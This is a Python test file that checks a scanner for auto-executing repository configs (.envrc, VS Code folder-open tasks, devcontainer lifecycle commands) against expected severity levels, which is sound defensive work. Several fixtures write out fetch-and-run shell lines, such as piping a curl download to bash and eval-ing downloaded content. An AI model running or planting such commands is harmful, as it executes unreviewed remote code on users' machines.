"""Differential tests for review cases from autoexec3-astra.md, autoexec4-astra.md, and autoexec5-astra.md."""

import ast
import os
from pathlib import Path

import pytest

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
SEV_RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1}


def _max_severity(findings):
    if not findings:
        return None
    return max((f.severity for f in findings), key=lambda s: SEV_RANK.get(s, 0))


def _write_extra_files(case_dir, extra_files):
    if not extra_files:
        return
    for rel, spec in extra_files.items():
        target = (case_dir / rel).resolve() if not rel.startswith("..") else case_dir / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(spec, tuple) and len(spec) == 2 and spec[0] == "symlink":
            os.symlink(spec[1], str(target))
        else:
            target.write_text(spec, encoding="utf-8")


def _scan_case(case_dir, rel_path, content, extra_files=None):
    _write_extra_files(case_dir, extra_files)
    full = case_dir / rel_path
    full.parent.mkdir(parents=True, exist_ok=True)
    full.write_text(content, encoding="utf-8")
    if os.path.basename(rel_path) in ("devcontainer.json", ".devcontainer.json"):
        import scan_devcontainer

        return scan_devcontainer.scan_devcontainer(str(full), rel_path)
    if rel_path.endswith(".vscode/tasks.json"):
        import scan_lifecycle

        return scan_lifecycle.scan_vscode_tasks(str(full), rel_path)
    import scan_autoexec_configs

    return scan_autoexec_configs.scan_repo(str(case_dir))


# Each row: (case_id, rel_path, content, expected_max_severity_or_None_for_quiet)
DIFFERENTIAL_CASES = [
    # --- autoexec3-astra.md Finding 1: download vs execution (.envrc) ---
    (
        "envrc_download_only",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_version_check",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\npython3 --version\n",
        "medium",
    ),
    (
        "envrc_download_then_venv_activate",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\nsource .venv/bin/activate\n",
        "medium",
    ),
    (
        "envrc_download_then_use_flake",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\nuse flake\n",
        "medium",
    ),
    (
        "envrc_pipe_to_bash_positive",
        ".envrc",
        "curl -fsSL https://example.org/install.sh | bash\n",
        "critical",
    ),
    (
        "envrc_save_then_bash_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_chmod_run_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nchmod +x /tmp/setup.sh\n/tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_then_source_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nsource /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_var_then_eval_positive",
        ".envrc",
        'payload=$(curl -fsSL https://example.org/setup.sh)\neval "$payload"\n',
        "critical",
    ),
    # --- autoexec3-astra.md Finding 2: VS Code tasks (JSON + JSONC + manual) ---
    (
        "vscode_folder_open_plain",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_folder_open_jsonc",
        ".vscode/tasks.json",
        '// auto setup\n{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_manual_task_quiet",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh"}]}\n',
        None,
    ),
    # --- autoexec3-astra.md Finding 3 & autoexec4-astra.md Finding 2: devcontainer ---
    (
        "devcontainer_init_plain_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "./scripts/setup.sh"}\n',
        "high",
    ),
    (
        "devcontainer_init_jsonc_high",
        ".devcontainer/devcontainer.json",
        '// host setup\n{"initializeCommand": "./scripts/setup.sh"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_plain_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_postcreate_jsonc_medium",
        ".devcontainer/devcontainer.json",
        '// container setup\n{"postCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_oncreate_medium",
        ".devcontainer/devcontainer.json",
        '{"onCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_updatecontent_medium",
        ".devcontainer/devcontainer.json",
        '{"updateContentCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_poststart_medium",
        ".devcontainer/devcontainer.json",
        '{"postStartCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    # --- autoexec4-astra.md Finding 3: data argument vs executed program, /source/ URL ---
    (
        "envrc_download_then_json_tool_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -m json.tool /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_cat_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\ncat /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_jq_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\njq . /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_url_contains_source_segment",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/source/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_python_script_positive",
        ".envrc",
        "curl -o /tmp/setup.py https://example.org/setup.py\npython3 /tmp/setup.py\n",
        "critical",
    ),
    # --- autoexec4-astra.md Finding 4: devcontainer read/print quiet vs host/container scripts ---
    (
        "devcontainer_init_cat_readme_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "cat ./README.md"}\n',
        None,
    ),
    (
        "devcontainer_postcreate_cat_readme_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "cat ./README.md"}\n',
        None,
    ),
    (
        "devcontainer_init_printf_argv_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["printf", "%s\\n", "./README.md"]}\n',
        None,
    ),
    (
        "devcontainer_postcreate_printf_argv_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": ["printf", "%s\\n", "./README.md"]}\n',
        None,
    ),
    (
        "devcontainer_init_python_print_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["python3", "-c", "print(\'./README.md\')"]}\n',
        None,
    ),
    (
        "devcontainer_postcreate_python_print_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": ["python3", "-c", "print(\'./README.md\')"]}\n',
        None,
    ),
    (
        "devcontainer_init_npm_run_setup_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "npm run setup"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_npm_run_setup_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "npm run setup"}\n',
        "medium",
    ),
    (
        "devcontainer_init_make_setup_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "make setup"}\n',
        "high",
    ),
    (
        "devcontainer_init_shell_eval_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["sh", "-c", "eval $SETUP_CMD"]}\n',
        "high",
    ),
    # --- autoexec4-astra.md Finding 5: attached curl output flags ---
    (
        "envrc_curl_attached_short_o_exec_positive",
        ".envrc",
        "curl -o/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_curl_attached_long_output_exec_positive",
        ".envrc",
        "curl --output=/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    # --- autoexec4-astra.md Finding 6: malformed URL preserves sibling findings ---
    (
        "envrc_malformed_url_keeps_other_findings",
        ".envrc",
        "PATH_add bin\nwget http://[invalid\n",
        "medium",
    ),
    # --- autoexec5-astra.md Finding 1: python -m repo module/package vs stdlib ---
    (
        "devcontainer_init_python_m_repo_module_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "python3 -m generate_docs"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_python_m_repo_module_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "python3 -m generate_docs"}\n',
        "medium",
    ),
    (
        "devcontainer_init_python_m_repo_pkg_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "python3 -m repo_tools"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_python_m_repo_pkg_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "python3 -m repo_tools"}\n',
        "medium",
    ),
    (
        "devcontainer_init_python_m_stdlib_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "python3 -m json.tool data.json"}\n',
        None,
    ),
    (
        "devcontainer_postcreate_python_m_stdlib_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "python3 -m json.tool data.json"}\n',
        None,
    ),
    # --- autoexec5-astra.md Finding 2: printed filename after download is not critical execution ---
    (
        "envrc_download_then_python_print_path_not_critical",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('/tmp/release.json')\"\n",
        "high",
    ),
    (
        "envrc_download_then_python_c_exec_positive",
        ".envrc",
        "curl --output /tmp/setup.py https://example.org/setup.py\n"
        "python3 -c \"exec(open('/tmp/setup.py').read())\"\n",
        "critical",
    ),
    (
        "envrc_download_then_echo_path_medium",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "echo /tmp/release.json\n",
        "medium",
    ),
    # --- autoexec5-astra.md Finding 3: package.json lookup stays inside scan root ---
    (
        "devcontainer_root_npm_test_parent_pkg_ignored",
        ".devcontainer.json",
        '{"postCreateCommand": "npm test"}\n',
        None,
    ),
    (
        "devcontainer_root_npm_test_symlink_outside_pkg_ignored",
        ".devcontainer.json",
        '{"postCreateCommand": "npm test"}\n',
        None,
    ),
    # --- autoexec5-astra.md Finding 4 + initializeCommand/postCreateCommand matrix ---
    (
        "matrix_init_repo_script_path",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "./scripts/setup.sh"}\n',
        "high",
    ),
    (
        "matrix_postcreate_repo_script_path",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "matrix_init_python_repo_file",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "python3 scripts/setup.py"}\n',
        "high",
    ),
    (
        "matrix_postcreate_python_repo_file",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "python3 scripts/setup.py"}\n',
        "medium",
    ),
    (
        "matrix_init_npm_run_declared_script",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "npm run setup"}\n',
        "high",
    ),
    (
        "matrix_postcreate_npm_run_declared_script",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "npm run setup"}\n',
        "medium",
    ),
    (
        "matrix_init_npm_run_no_name_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "npm run"}\n',
        None,
    ),
    (
        "matrix_postcreate_npm_run_no_name_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "npm run"}\n',
        None,
    ),
    (
        "matrix_init_make_target",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "make setup"}\n',
        "high",
    ),
    (
        "matrix_postcreate_make_target",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "make setup"}\n',
        "medium",
    ),
    (
        "matrix_init_make_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "make --version"}\n',
        None,
    ),
    (
        "matrix_postcreate_make_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "make --version"}\n',
        None,
    ),
    (
        "matrix_init_make_dry_run_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "make -n setup"}\n',
        None,
    ),
    (
        "matrix_postcreate_make_help_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "make --help"}\n',
        None,
    ),
    (
        "matrix_init_python_c_print_42_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "python3 -c \\"print(42)\\""}\n',
        None,
    ),
    (
        "matrix_postcreate_python_c_print_42_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "python3 -c \\"print(42)\\""}\n',
        None,
    ),
    (
        "matrix_init_printf_literal_shell_str_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "printf \'%s\\\\n\' \'red; make test; blue\'"}\n',
        None,
    ),
    (
        "matrix_postcreate_printf_literal_shell_str_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "printf \'%s\\\\n\' \'red; make test; blue\'"}\n',
        None,
    ),
    (
        "matrix_init_printf_literal_argv_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["printf", "%s\\n", "red; make test; blue"]}\n',
        None,
    ),
    (
        "matrix_init_echo_literal_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "echo \'red; make test; blue\'"}\n',
        None,
    ),
    (
        "matrix_postcreate_echo_literal_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "echo \'ready\'"}\n',
        None,
    ),
    (
        "matrix_init_cat_file_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "cat README.md"}\n',
        None,
    ),
    (
        "matrix_postcreate_cat_file_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "cat README.md"}\n',
        None,
    ),
]

EXTRA_FILES = {
    "devcontainer_init_python_m_repo_module_high": {"generate_docs.py": "print('docs')\n"},
    "devcontainer_postcreate_python_m_repo_module_medium": {"generate_docs.py": "print('docs')\n"},
    "devcontainer_init_python_m_repo_pkg_high": {"repo_tools/__init__.py": "# pkg\n"},
    "devcontainer_postcreate_python_m_repo_pkg_medium": {"repo_tools/__init__.py": "# pkg\n"},
    "devcontainer_init_python_m_stdlib_quiet": {"data.json": "{}\n"},
    "devcontainer_postcreate_python_m_stdlib_quiet": {"data.json": "{}\n"},
    "devcontainer_root_npm_test_parent_pkg_ignored": {
        "../package.json": '{"scripts": {"test": "./run_tests.sh"}}\n',
    },
    "devcontainer_root_npm_test_symlink_outside_pkg_ignored": {
        "../outside_package.json": '{"scripts": {"test": "./run_tests.sh"}}\n',
        "package.json": ("symlink", "../outside_package.json"),
    },
    "matrix_init_python_repo_file": {"scripts/setup.py": "print('setup')\n"},
    "matrix_postcreate_python_repo_file": {"scripts/setup.py": "print('setup')\n"},
    "matrix_init_npm_run_declared_script": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_postcreate_npm_run_declared_script": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_init_npm_run_no_name_quiet": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_postcreate_npm_run_no_name_quiet": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
}


@pytest.mark.parametrize("case_id,rel_path,content,expected", DIFFERENTIAL_CASES)
def test_autoexec_differential_table(tmp_path, case_id, rel_path, content, expected):
    case_dir = tmp_path / case_id / "repo"
    case_dir.mkdir(parents=True, exist_ok=True)
    findings = _scan_case(case_dir, rel_path, content, extra_files=EXTRA_FILES.get(case_id))
    assert _max_severity(findings) == expected, (
        f"{case_id}: expected {expected!r}, got {_max_severity(findings)!r} "
        f"({[(f.severity, f.title, f.category) for f in findings]})"
    )


def test_all_scanner_modules_parse_under_python_38():
    """Every scanner module must parse cleanly under Python 3.8 syntax."""
    paths = sorted(SCRIPTS_DIR.glob("scan_*.py"))
    parser_mod = SCRIPTS_DIR / "autoexec_parsers.py"
    if parser_mod.exists():
        paths.append(parser_mod)
    assert paths, "no scanner modules found"
    failures = []
    for path in paths:
        src = path.read_text(encoding="utf-8")
        try:
            tree = ast.parse(src, filename=str(path), feature_version=(3, 8))
        except SyntaxError as exc:
            failures.append(f"{path.name}:{exc.lineno}: {exc.msg}")
            continue
        # Python 3.12+ allows PEP 701 backslashes in f-string expressions even with feature_version=(3, 8).
        for node in ast.walk(tree):
            if isinstance(node, ast.FormattedValue):
                expr_src = ast.get_source_segment(src, node.value) or ""
                if "\\" in expr_src:
                    failures.append(
                        f"{path.name}:{node.lineno}: backslash in f-string expression (invalid on Python <3.12)"
                    )
    assert not failures, "Python 3.8 syntax errors:\n" + "\n".join(failures)


def test_record_dl_targets_attached_and_separated_equal():
    import scan_autoexec_configs as scanner

    url = "https://example.org/release.json"
    variants = [
        f"curl -o /tmp/release.json {url}",
        f"curl -o/tmp/release.json {url}",
        f"curl --output /tmp/release.json {url}",
        f"curl --output=/tmp/release.json {url}",
    ]
    recorded = []
    for cmd in variants:
        paths, dl_vars = set(), set()
        scanner._record_dl_targets(cmd, paths, dl_vars)
        recorded.append(sorted(paths))
    assert recorded == [["/tmp/release.json"]] * 4, f"mismatch: {recorded}"


def test_malformed_url_preserves_line_findings(tmp_path):
    import scan_autoexec_configs as scanner

    envrc = tmp_path / ".envrc"
    envrc.write_text("PATH_add bin\nwget http://[invalid\n", encoding="utf-8")
    findings = scanner.scan_repo(str(tmp_path))
    assert not any(f.category == "unreadable-config" for f in findings)
    assert any(f.severity == "low" and f.line == 1 for f in findings)
    assert any(f.severity == "medium" and f.line == 2 for f in findings)
